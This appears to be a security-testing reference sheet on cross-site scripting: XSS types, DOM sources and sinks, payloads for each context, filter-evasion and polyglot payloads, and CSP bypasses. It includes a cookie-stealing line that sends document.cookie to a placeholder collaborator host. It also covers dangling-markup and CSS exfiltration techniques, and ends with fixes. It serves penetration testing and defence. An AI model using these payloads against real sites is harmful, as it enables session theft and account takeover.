# Cross-Site Scripting (XSS) — deep

> Sources: PortSwigger XSS Academy, HackTricks (xss), PayloadsAllTheThings, OWASP WSTG-INPV-01,
> Cheatsheet (portswigger XSS cheat sheet). Tools: Burp Repeater/Intruder, DOM Invader,
> **dalfox**, **XSStrike**, **kxss** + **Gxss**, hackvertor. Janus: `xss` (passive reflection + active canary probe) + `bridge/analyzer` (DOM sinks).

## What
Attacker-controlled input is reflected into a response (reflected), stored and served later
(stored), or flows into a client-side sink (DOM) without correct context-encoding → JS runs in
the victim's origin → session theft, ATO, keylogging, worming.

## Three types
- **Reflected**: input echoed in the immediate response (search, error, params).
- **Stored**: input saved (profile name, review, support message) and rendered to others. Highest impact.
- **DOM**: client-side JS reads a `source` and writes a `sink` without sanitization — server never sees the payload (after `#`).

## Where to look
Every reflection of user input: query/path/body params, headers echoed in page (`Referer`,
`User-Agent`, `X-Forwarded-*`), filenames, JSON rendered to HTML, error messages, `name`/`bio`
fields, markdown, SVG/`<img>` uploads, PDF generators, email HTML, admin panels (stored → admin).

## DOM sources → sinks (the DOM-XSS map)
```
sources: location.{href,search,hash}, document.{URL,referrer,cookie}, postMessage,
         localStorage/sessionStorage, window.name
sinks:   eval, Function, setTimeout/Interval(str), element.innerHTML/outerHTML,
         insertAdjacentHTML, document.write/writeln, jQuery $(), .html(), .append(),
         location/href assignment, el.src/.setAttribute, Range.createContextualFragment
```
Use **DOM Invader** (Burp browser) to auto-trace source→sink and `postMessage` listeners.

## Context decides the payload
1. **HTML body**: `<script>alert(document.domain)</script>`, `<img src=x onerror=alert(1)>`,
   `<svg onload=alert(1)>`.
2. **HTML attribute** (inside `"`): `"><svg onload=alert(1)>` or break out `" onmouseover=alert(1) x="`.
3. **Unquoted attribute**: ` onfocus=alert(1) autofocus `.
4. **Inside `<script>`** (JS string): `</script><img src=x onerror=alert(1)>` or `'-alert(1)-'`
   or `';alert(1)//`.
5. **JS template / event handler**: `${alert(1)}`, `'-alert(1)-'`.
6. **URL attribute** (`href`/`src`): `javascript:alert(1)`.
7. **CSS**: `expression()` (old IE), or `</style>` breakout.

## Payload catalogue (filter-aware)
```
# baseline
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.cookie)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
# no parentheses (WAF)
<script>alert`1`</script>   <img src=x onerror="alert`1`">
# no spaces
<img/src/onerror=alert(1)>
<svg//onload=alert(1)>
# event handlers that fire without interaction
onload onerror onanimationstart(+CSS) onfocus+autofocus ontoggle onpointerenter
# attribute/script breakout
"><svg onload=alert(1)>      '-alert(1)-'      </script><svg onload=alert(1)>
# href/src
javascript:alert(1)   data:text/html,<script>alert(1)</script>
# polyglot (works in many contexts)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarea/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
# exfil (replace alert → fetch to collaborator)
<img src=x onerror="new Image().src='https://COLLAB/?c='+document.cookie">
```

## CSP bypass (when a Content-Security-Policy exists)
- Dump CSP: look for `script-src` gaps. Common bypasses:
  - allowlisted CDN hosting a known JSONP/AngularJS/Vue gadget → `callback=alert(1)`.
  - `unsafe-inline` present → inline script runs.
  - `nonce` reflected/predictable, or injected before a legit `<script nonce=...>` → steal the nonce.
  - `base-uri` missing → `<base href>` hijack of relative script src.
  - `strict-dynamic` + a trusted loader you can feed.
  - dangling-markup / `img-src` exfil when script is blocked.
- Tool: **CSP Evaluator** (Google) to spot the weak directive.

## Methodology
1. Spray a unique canary (`ar7k9z`) across query, path, POST form/JSON, headers, cookies, multipart filenames, and JS-mined parameters; evaluate every reflection occurrence (not only the first) for context-breaking character survival.
2. For each reflection, parse the exact lexical context (`html_body`, attribute, URL scheme, JS string/template, `ssr_json_script`, `svg_xml`) and run benign structural follow-ups (`<ar-probe data-ar="1">`, `<b><h1>` HTML formatting injection fallback when `<ar-probe>` is stripped, custom scheme `ar7k9z:probe`, CSTI `ar7{{7*7}}z`), plus multi-context shotgun polyglot triage (`ar7k9z'"<>{{1337*3}}[1337*3]${1337*3}`) via Strategy/DeepThinker.
3. Trace DOM & modern async sources (`location.*`, `postMessage`, `WebSocket`, `EventSource`, `BroadcastChannel`, `dataset`) to HTML/eval/Markdown sinks (`innerHTML`, `dangerouslySetInnerHTML`, `v-html`, `x-html`) and verify DOM mutations in headless browser.
4. Correlate stored A/B cross-user flows and post-submit re-fetches (`302` redirects and `200` listing routes); audit persistent fields for authorized OOB Blind XSS tracking.
5. Check CSP & browser defenses: static/reused CSP nonces across requests, missing `base-uri` alongside relative `<script src>`, `<script type="importmap">` exposure, missing `Trusted-Types`, and missing `charset` on entity-encoded HTML (ISO-2022-JP encoding-differential risk).
6. Probe sanitized reflections with inert foreign-namespace markup (`<svg><style><ar-probe>`) for mXSS parser differentials, and flag unclosed `<` near forms/tokens as dangling markup.

## Signals
- Canary reflected unencoded with context-breaking characters intact at any occurrence in HTML, SVG, or SSR JSON `<script>` blocks (`__NEXT_DATA__`/`__NUXT_DATA__`).
- Inert `<ar-probe data-ar="1">` parsed into live DOM from query, fragment, or `postMessage`.
- Source-to-sink JS flow (`location`/`WebSocket`/`EventSource`/`data-*` -> HTML/eval sink) without `Trusted-Types` or origin validation.
- Entity-encoded HTML response missing explicit `charset` (`Content-Type` / `<meta charset>`); static CSP nonce across requests; CSP missing `base-uri` with relative `<script src>`.

## Real variants
- **Blind XSS** (stored in admin/support tooling): map persistent fields and correlate via authorized OOB tokens.
- **mXSS & parser differentials** (mutation): innerHTML re-parsing across HTML/SVG/MathML namespaces turns inert markup into active nodes.
- **SSR Hydration JSON XSS**: unescaped `<`/`>` inside `<script id="__NEXT_DATA__">` / `__NUXT_DATA__` enables `</script>` breakout even when `"` is escaped.
- **Charset / ISO-2022-JP differential XSS**: missing explicit `charset=utf-8` allows browser auto-detection shifts around entity encoding.
- **Dangling markup, `<base href>` & Import-Map hijacking**: `<` without `>` captures downstream CSRF/nonce tokens; missing `base-uri` lets `<base href>` hijack relative scripts.
- **CSS Injection & LESS Escalation (`css_injection_reflected`)**: Unescaped `;`, `:`, `}` inside `<style>`, `style="..."`, or `text/css` theme responses enables attribute-selector data exfiltration (`[value^="..."]`, `:has()`, font `unicode-range`), UI redressing, and server-side LESS `@import (inline)` LFI/SSRF chains (`chain_css_injection_data_exfil`, `chain_less_injection_lfi_ssrf`).
- **Script gadgets & async DOM XSS**: `data-*` attribute readers, `htmx`/`Alpine`/`Markdown` sinks, `WebSocket`/`EventSource` handlers, SVG/file uploads, and `postMessage` listeners lacking `event.origin` checks.

## Fix
Context-aware output encoding; explicit `Content-Type: text/html; charset=utf-8` and `<meta charset="utf-8">`; escape `<`/`>` as `\u003c`/`\u003e` in SSR JSON `<script>` blocks; strict per-request nonce CSP with `base-uri 'self'` and `require-trusted-types-for 'script'`; `HttpOnly` cookies; `X-Content-Type-Options: nosniff`; maintained DOM sanitization (DOMPurify).
